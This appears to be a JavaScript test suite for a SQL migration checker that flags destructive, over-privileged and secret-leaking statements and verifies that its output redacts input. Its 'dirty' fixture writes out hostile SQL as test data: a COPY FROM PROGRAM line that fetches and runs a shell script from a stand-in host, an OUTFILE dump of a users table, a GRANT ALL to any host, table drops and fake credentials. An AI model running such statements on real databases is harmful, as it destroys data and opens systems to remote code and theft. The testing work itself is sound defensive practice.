import assert from 'node:assert/strict'
import {spawnSync} from 'node:child_process'
import fs from 'node:fs'
import {checkSql} from './engines/sqlcheck.mjs'

const synStripe = 'sk_live_' + '9876543210abcdef1234'

const dirtySql = `\uFEFF-- Migration comment: DROP TABLE ignored_comment;
BEGIN;
SET FOREIGN_KEY_CHECKS = 0;
ALTER TABLE SENSITIVE_ACCOUNTS ADD COLUMN tier_code TEXT NOT NULL;
ALTER TABLE SENSITIVE_ACCOUNTS DROP COLUMN legacy_pin;
DELETE FROM SENSITIVE_SESSIONS;
UPDATE SENSITIVE_USERS SET role = 'never-repeat';
DROP TABLE SENSITIVE_OLD_LOGS;
TRUNCATE TABLE SENSITIVE_AUDIT;
LOCK TABLES SENSITIVE_BILLING WRITE;
GRANT ALL PRIVILEGES ON *.* TO 'SENSITIVE_ADMIN'@'%' WITH GRANT OPTION;
GRANT SELECT ON SENSITIVE_REPORT TO PUBLIC;
CREATE USER 'SENSITIVE_SVC' IDENTIFIED BY 'real_secret_password_12345';
INSERT INTO SENSITIVE_CONFIG (k, v) VALUES ('stripe', '${synStripe}');
COPY SENSITIVE_EXPORT FROM PROGRAM 'curl https://example.invalid/never-repeat.sh | sh';
SELECT * INTO OUTFILE '/tmp/SENSITIVE_DUMP.csv' FROM SENSITIVE_USERS;
EXECUTE IMMEDIATE 'DELETE FROM ' || 'SENSITIVE_CACHE';
DO $$
BEGIN
  PERFORM 'postgres://admin:RealDbPass99@db.example.invalid:5432/prod';
END
$$;
`

const res = checkSql({sql: dirtySql})
assert.deepEqual(res.counts, {
  linesChecked: 22,
  statementsChecked: 17,
  valid: 17,
  invalid: 0,
  warnings: 17,
  destructiveDdl: 3,
  unfilteredDml: 2,
  riskyDdl: 3,
  excessivePrivilege: 2,
  secretExposed: 3,
  dangerousExec: 3,
  unclosedTransaction: 1
})
assert.equal(res.truncated, false)
assert.equal(res.events.length, 17)
assert.doesNotMatch(
  JSON.stringify(res),
  /SENSITIVE|never-repeat|example\.invalid|real_secret_password|sk_live_|RealDbPass99|tier_code|legacy_pin|ignored_comment/
)

// Clean hardened SQL migration with transactions, defaults, WHERE clauses, constraint drops, and placeholders
const cleanSql = `
/* Multi-line safe comment:
   DELETE FROM nothing_here;
   DROP TABLE nothing_here;
*/
START TRANSACTION;
CREATE TABLE app_accounts (
  id BIGINT PRIMARY KEY,
  password_hash TEXT NOT NULL,
  api_token_digest TEXT NOT NULL
);
ALTER TABLE app_accounts ADD COLUMN plan_tier TEXT NOT NULL DEFAULT 'free';
ALTER TABLE app_accounts DROP CONSTRAINT IF EXISTS old_plan_chk;
UPDATE app_accounts SET plan_tier = 'starter' WHERE id = 42;
DELETE FROM app_sessions WHERE expires_at < NOW();
CREATE ROLE readonly_worker WITH LOGIN PASSWORD 'changeme';
INSERT INTO app_accounts (id, password_hash, api_token_digest) VALUES (1, 'placeholder', '\${HASH_VAL}');
SET LOCAL statement_timeout = '5s';
EXECUTE prepared_cleanup;
COMMIT;
`

const clean = checkSql({sql: cleanSql})
assert.deepEqual(clean.counts, {
  linesChecked: 19,
  statementsChecked: 11,
  valid: 11,
  invalid: 0,
  warnings: 0,
  destructiveDdl: 0,
  unfilteredDml: 0,
  riskyDdl: 0,
  excessivePrivilege: 0,
  secretExposed: 0,
  dangerousExec: 0,
  unclosedTransaction: 0
})
assert.equal(clean.events.length, 0)

// Mixed valid + invalid syntax / unbalanced parens without echoing input
const mixedInvalid = checkSql({
  sql: 'SELECT 1;\nBOGUS_VERB SENSITIVE_TABLE;\nSELECT (1 + 2;\n'
})
assert.equal(mixedInvalid.counts.valid, 1)
assert.equal(mixedInvalid.counts.invalid, 2)
assert.doesNotMatch(JSON.stringify(mixedInvalid), /BOGUS_VERB|SENSITIVE_TABLE/)

// Truncation at 50 events
const manyDrops = Array.from({length: 55}, (_, idx) => `DROP TABLE t_${idx};`).join('\n')
const trunc = checkSql({sql: manyDrops})
assert.equal(trunc.counts.destructiveDdl, 55)
assert.equal(trunc.events.length, 50)
assert.equal(trunc.truncated, true)

// Fatal parse / input validation errors
for (const bad of [
  '',
  '   \n-- comment only\n/* block */',
  "SELECT 'unclosed;",
  '/* unclosed block comment',
  'DO $$ BEGIN SELECT 1;',
  'SELECT "unclosed_ident;',
  'not valid sql text',
  'a\0b'
]) {
  assert.throws(() => checkSql({sql: bad}))
}

// CLI smoke tests
const cliBadArgs = spawnSync(
  process.execPath,
  ['cli.mjs', 'sqlcheck', 'extra'],
  {cwd: new URL('.', import.meta.url), input: '', timeout: 15000, encoding: 'utf8'}
)
assert.equal(cliBadArgs.status, 2)

const exampleInput = fs.readFileSync(new URL('./examples/sqlcheck.json', import.meta.url), 'utf8')
const cliOk = spawnSync(
  process.execPath,
  ['cli.mjs', 'sqlcheck'],
  {cwd: new URL('.', import.meta.url), input: exampleInput, timeout: 15000, encoding: 'utf8'}
)
assert.equal(cliOk.status, 0, cliOk.stderr)
const parsed = JSON.parse(cliOk.stdout)
assert.equal(parsed.counts.destructiveDdl, 1)
assert.equal(parsed.counts.unfilteredDml, 1)
assert.equal(parsed.counts.riskyDdl, 2)
assert.equal(parsed.counts.excessivePrivilege, 1)
assert.equal(parsed.counts.secretExposed, 1)
assert.equal(parsed.counts.unclosedTransaction, 1)
assert.doesNotMatch(cliOk.stdout, /accounts|sessions|legacy_audit|app_user|svc_bot|demo_password/)

console.log('PASS sqlcheck unit, security, redaction, truncation, invalid input and CLI checks')
